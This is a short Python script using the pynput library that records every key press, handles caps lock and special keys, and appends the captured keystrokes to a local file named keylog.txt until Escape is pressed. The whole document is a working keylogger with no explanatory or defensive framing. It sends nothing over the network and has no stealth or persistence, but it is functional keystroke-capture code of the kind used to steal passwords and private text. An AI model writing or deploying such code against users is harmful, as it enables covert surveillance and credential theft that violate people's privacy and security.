from pynput.keyboard import Key, Listener

caps = False

def press(key):
    global caps

    if key == Key.caps_lock:
        caps = not caps
        return

    if key == Key.esc:
        return False

    if hasattr(key, 'char') and key.char is not None:
        letter = key.char

        if caps:
            letter = letter.upper()
        else:
            letter = letter.lower()

    else:
        if key == Key.space:
            letter = ' '

        elif key == Key.enter:
            letter = '\n'

        else:
            letter = f'[{key.name}]'

    with open("keylog.txt", "a") as f:
        f.write(letter)

with Listener(on_press=press) as l:
    l.join()